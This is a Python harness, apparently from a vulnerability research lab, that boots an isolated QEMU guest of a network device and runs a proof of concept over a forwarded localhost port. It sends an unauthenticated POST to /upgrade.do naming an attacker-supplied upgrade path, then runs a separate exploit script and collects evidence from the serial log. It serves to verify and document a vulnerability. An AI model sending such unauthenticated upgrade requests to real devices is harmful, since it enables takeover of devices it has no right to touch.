#!/usr/bin/env python3
"""Boot the B04-17 lab guest once, drive the PoC over the host-forwarded port and
capture the guest's evidence dump from the serial console.

usage (cwd = _work/emu):  python3 run_poc.py --pocdir <dir> --out <outdir> [kvm|tcg]
Only one VM is started; it is always terminated on exit.
"""
import argparse
import datetime
import os
import shlex
import signal
import socket
import subprocess as sp
import sys
import time
from pathlib import Path

NAME = 'DIH-1000X__B04-17-6000V'
ap = argparse.ArgumentParser()
ap.add_argument('--pocdir', required=True)
ap.add_argument('--out', required=True)
ap.add_argument('--accel', default='kvm')
ap.add_argument('--user', default='admin')
ap.add_argument('--password', default='admin')
a = ap.parse_args()
work = Path('_work')
out = Path(a.out)
out.mkdir(parents=True, exist_ok=True)
console = out / 'console.log'


def stamp():
    return datetime.datetime.now(datetime.timezone.utc).isoformat()


def trace(argv):
    with (out / 'actual-commands.log').open('a') as log:
        print(stamp(), shlex.join([str(x) for x in argv]), file=log)


def stop(sig, frame):
    raise SystemExit(128 + sig)


for sig in (signal.SIGTERM, signal.SIGHUP):
    signal.signal(sig, stop)

existing = sp.run(['pgrep', '-a', 'qemu-system'], capture_output=True, text=True).stdout
(out / 'qemu.before.txt').write_text(existing)
if NAME in existing:
    sys.exit('a %s VM is already running' % NAME)

with socket.socket() as s:
    s.bind(('127.0.0.1', 0))
    port = s.getsockname()[1]

cmd = ['qemu-system-x86_64', '-name', NAME, '-machine', 'pc', '-accel', a.accel,
       '-cpu', 'host' if a.accel == 'kvm' else 'max', '-m', '3072', '-smp', '2', '-nodefaults',
       '-no-reboot', '-display', 'none', '-monitor', 'none', '-serial', 'stdio',
       '-kernel', str(next((work / 'kernel/boot').glob('vmlinuz-*'))), '-initrd', str(work / 'guest.cpio'),
       '-append', 'console=ttyS0,115200 earlyprintk=serial,ttyS0,115200 rdinit=/init panic=2 loglevel=7 '
                  'net.ifnames=0 random.trust_cpu=on',
       '-netdev', 'user,id=lan,restrict=on,ipv6=off,hostfwd=tcp:127.0.0.1:%d-10.0.2.15:80' % port,
       '-device', 'virtio-net-pci,netdev=lan,mac=52:54:00:04:17:01', '-device', 'virtio-rng-pci',
       '-pidfile', str(out / 'qemu.pid')]
trace(cmd)
info = {'vm': NAME, 'host_port': port, 'accel': a.accel, 'start': stamp(), 'pocdir': a.pocdir}
t0 = time.monotonic()
ready = False
rc = 1
with console.open('wb') as serial, (out / 'qemu.stderr').open('wb') as err:
    proc = sp.Popen(cmd, stdin=sp.PIPE, stdout=serial, stderr=err)
    info['pid'] = proc.pid
    print('started', proc.pid, 'hostfwd 127.0.0.1:%d -> 10.0.2.15:80' % port, stamp(), flush=True)
    try:
        until = time.monotonic() + (200 if a.accel == 'kvm' else 600)
        while time.monotonic() < until:
            data = console.read_bytes()
            if b'=== LAB PROBE NOW ===' in data:
                ready = True
                break
            if proc.poll() is not None or b'Kernel panic' in data:
                break
            time.sleep(0.5)
        info['serial_ready'] = ready
        info['elapsed_to_ready_s'] = round(time.monotonic() - t0, 2)
        print('ready' if ready else 'NOT ready', info['elapsed_to_ready_s'], flush=True)
        if ready:
            time.sleep(1)
            # raw capture of the anonymous request (headers + body) for the auth-boundary evidence
            curl = ['curl', '-q', '--noproxy', '*', '--http1.1', '--connect-timeout', '4', '--max-time', '20', '-sS', '-i',
                    '-X', 'POST', '--data', 'path=/usr/local/upgrades/bootpoc', 'http://127.0.0.1:%d/upgrade.do' % port]
            trace(curl)
            c = sp.run(curl, capture_output=True, text=True)
            (out / 'unauth_upgrade.raw').write_text(c.stdout)
            (out / 'unauth_upgrade.stderr').write_text(c.stderr)
            print('anonymous POST /upgrade.do (curl):', c.stdout.replace('\r\n', ' | ')[:600], flush=True)
            poc = [sys.executable, '-I', str(Path('out/poc.py').resolve()), '--host', '127.0.0.1', '--port', str(port),
                   '--pocdir', str(Path(a.pocdir).resolve()), '--out', str((out / 'transcript.txt').resolve()),
                   '--user', a.user, '--password', a.password]
            trace(poc)
            r = sp.run(poc, capture_output=True, text=True, timeout=400)
            (out / 'poc.stdout').write_text(r.stdout)
            (out / 'poc.stderr').write_text(r.stderr)
            info['poc_rc'] = r.returncode
            print(r.stdout[-3000:], flush=True)
            time.sleep(3)
            proc.stdin.write(b'finish\n')
            proc.stdin.flush()
            try:
                proc.wait(timeout=120)
            except sp.TimeoutExpired:
                info['host_stop'] = 'timeout after finish'
    finally:
        if proc.poll() is None:
            info['host_stop'] = 'SIGTERM'
            proc.terminate()
            try:
                proc.wait(timeout=15)
            except sp.TimeoutExpired:
                proc.kill()
                proc.wait()
        info['exit_code'] = proc.returncode
        info['end'] = stamp()
        info['duration_s'] = round(time.monotonic() - t0, 2)
        log = console.read_bytes()
        info['evidence_marker'] = b'=== LAB EVIDENCE END ===' in log
        info['poweroff_marker'] = b'=== LAB POWER OFF ===' in log
        for key, filename in [('EVIDENCE', 'evidence.txt'), ('DB', 'db_init.txt')]:
            marker = ('=== LAB ' + key + (' BEGIN ===' if key == 'EVIDENCE' else ' ===')).encode()
            endm = ('=== LAB ' + key + ' END ===').encode() if key == 'EVIDENCE' else b'=== LAB START ==='
            if marker in log and endm in log:
                (out / filename).write_bytes(log.split(marker, 1)[1].split(endm, 1)[0].replace(b'\r', b''))
        up = log.split(b'=== LAB TOMCAT UP ===')
        if len(up) > 1 and b'=== LAB PROBE NOW ===' in up[1]:
            (out / 'tomcat_up.txt').write_bytes(up[1].split(b'=== LAB PROBE NOW ===')[0].replace(b'\r', b''))
        after = sp.run(['pgrep', '-a', 'qemu-system'], capture_output=True, text=True).stdout
        (out / 'qemu.after.txt').write_text(after)
        info['vm_left_behind'] = NAME in after
        import json
        (out / 'run.json').write_text(json.dumps(info, indent=2) + '\n')
        print('stopped', proc.pid, 'exit', proc.returncode, stamp(), flush=True)
        print(json.dumps(info), flush=True)
sys.exit(0 if ready and info['poc_rc'] == 0 and info['evidence_marker'] and info['poweroff_marker'] else 1)
